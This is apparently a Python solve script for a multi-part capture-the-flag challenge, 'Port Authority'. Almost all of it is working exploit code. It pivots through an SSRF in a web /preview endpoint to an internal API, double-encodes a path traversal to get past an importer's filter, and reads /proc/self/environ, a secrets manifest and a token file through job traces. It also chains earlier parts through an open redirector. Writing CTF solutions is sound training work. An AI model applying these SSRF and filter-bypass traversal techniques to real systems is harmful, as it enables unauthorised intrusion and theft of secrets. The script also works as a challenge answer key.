#!/usr/bin/env python3
"""Solve Port Authority: reach the internal API through the web /preview SSRF,
stage a double-encoded traversal profile, and read the renderer diagnostics from
the job trace one hop at a time until the clearance token appears.

Usage: solve.py [WEB_BASE] [--release-record BR42-...]
       solve.py [WEB_BASE] --part1-base URL --part2-base URL   (derive the record live)
The Berth Control release record comes from the previous challenge; pass it with
--release-record, or let the script derive it from Parts 1 and 2.
"""

import argparse
import json
import re
import sys
import time
from urllib.parse import quote, urlencode
from urllib.request import Request, urlopen

FLAG_RE = re.compile(r"CYBLTZ2026\{[^}]+\}")
CLEARANCE_MANIFEST_RE = re.compile(
    r"CLEARANCE_MANIFEST=(/run/secrets/clearance/[0-9a-f]+/manifest)"
)
FINAL_PATH_RE = re.compile(
    r"final_path=(/run/secrets/clearance/[0-9a-f]+/token-[0-9a-f]{16})"
)
INTERNAL_API = "http://api:9000"


class SolveError(RuntimeError):
    pass


def http_get(url, headers=None):
    with urlopen(Request(url, headers=headers or {}), timeout=8) as response:
        return response.read().decode("utf-8", errors="replace")


def http_post_json(url, payload, headers=None):
    body = json.dumps(payload).encode()
    hdrs = {
        "Content-Type": "application/json",
        "Accept": "application/json",
        **(headers or {}),
    }
    with urlopen(Request(url, data=body, headers=hdrs), timeout=8) as response:
        return json.loads(response.read())


def preview(base, target):
    # The public previewer is the SSRF pivot to the internal api:9000.
    return http_get(f"{base}/preview?" + urlencode({"url": target}))


def preview_json(base, target):
    body = preview(base, target)
    try:
        return json.loads(body)
    except json.JSONDecodeError as exc:
        raise SolveError(f"expected JSON from {target}, got:\n{body}") from exc


def prior_release_record(part1, part2):
    manifest = http_get(f"{part1}/manifest", {"Accept": "application/json"})
    booking_ref = json.loads(manifest)["_sealed_booking_ref"]
    released = http_post_json(f"{part1}/release", {"booking_ref": booking_ref})
    hint = released["routing_hint"]
    target = f"http://{hint['service']}:{hint['port']}/berths/{hint['berth']}"
    redirector = "http://public.afterlight.local:8080/redirect?next=" + quote(
        target, safe=""
    )
    imported = json.loads(
        http_get(
            f"{part2}/import?" + urlencode({"src": redirector}),
            {"X-Booking-Ref": booking_ref},
        )
    )
    return imported["release_record"]


def encode_profile_twice(path):
    # The importer decodes one percent layer and rejects raw traversal; the
    # worker's renderer decodes one more. Double-encode so the traversal only
    # appears inside the renderer. Letters stay readable to fit the length cap.
    def layer(value):
        return "".join(
            {"%": "%25", ".": "%2e", "/": "%2f", "\\": "%5c"}.get(ch, ch)
            for ch in value
        )

    return layer(layer(path))


def run_job(base, target_path, release_record):
    profile = encode_profile_twice("../../../" + target_path.lstrip("/"))
    manifest = {
        "cargo": "SIT-TRAINING-CONTAINER",
        "destination": "BRANI_GATE_04",
        "profile": profile,
    }
    staged = http_post_json(
        f"{base}/manifest/preview", manifest, {"X-Release-Record": release_record}
    )
    manifest_url = staged["internal_manifest_url"]

    imported = preview_json(
        base, f"{INTERNAL_API}/v1/import?src={quote(manifest_url, safe='')}"
    )
    job_id, trace = imported["job_id"], imported["trace"]
    print(f"[*] queued job {job_id} trace={trace}")

    status_url = f"{INTERNAL_API}/v1/jobs/{job_id}"
    events_url = f"{INTERNAL_API}/v1/jobs/{job_id}/events?trace={quote(trace, safe='')}"
    for _ in range(40):
        status = preview(base, status_url)
        if '"failed"' in status or '"complete"' in status:
            return preview(base, events_url)
        time.sleep(0.5)
    raise SolveError("job did not finish or events were unavailable")


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("base_url", nargs="?", default="http://127.0.0.1:22012")
    parser.add_argument("--part1-base", default="http://127.0.0.1:22010")
    parser.add_argument("--part2-base", default="http://127.0.0.1:22011")
    parser.add_argument(
        "--release-record",
        help="Berth Control record (skip deriving it from Parts 1-2)",
    )
    args = parser.parse_args()
    base = args.base_url.rstrip("/")
    release_record = args.release_record or prior_release_record(
        args.part1_base.rstrip("/"), args.part2_base.rstrip("/")
    )

    # 1. Leak the worker's environment to find the clearance manifest path.
    env_log = run_job(base, "/proc/self/environ", release_record)
    manifest_match = CLEARANCE_MANIFEST_RE.search(env_log)
    if not manifest_match:
        raise SolveError(f"CLEARANCE_MANIFEST not found:\n{env_log}")
    manifest_path = manifest_match.group(1)
    print(f"[*] leaked clearance manifest: {manifest_path}")

    # 2. Read that manifest to find the randomized final token path.
    manifest_log = run_job(base, manifest_path, release_record)
    final_match = FINAL_PATH_RE.search(manifest_log)
    if not final_match:
        raise SolveError(f"final_path not found:\n{manifest_log}")
    final_path = final_match.group(1)
    print(f"[*] recovered final clearance path: {final_path}")

    # 3. Read the final token.
    final_log = run_job(base, final_path, release_record)
    flag = FLAG_RE.search(final_log)
    if not flag:
        raise SolveError(f"flag not found:\n{final_log}")
    print(flag.group(0))


if __name__ == "__main__":
    try:
        main()
    except SolveError as exc:
        print(f"[-] {exc}", file=sys.stderr)
        raise SystemExit(1)
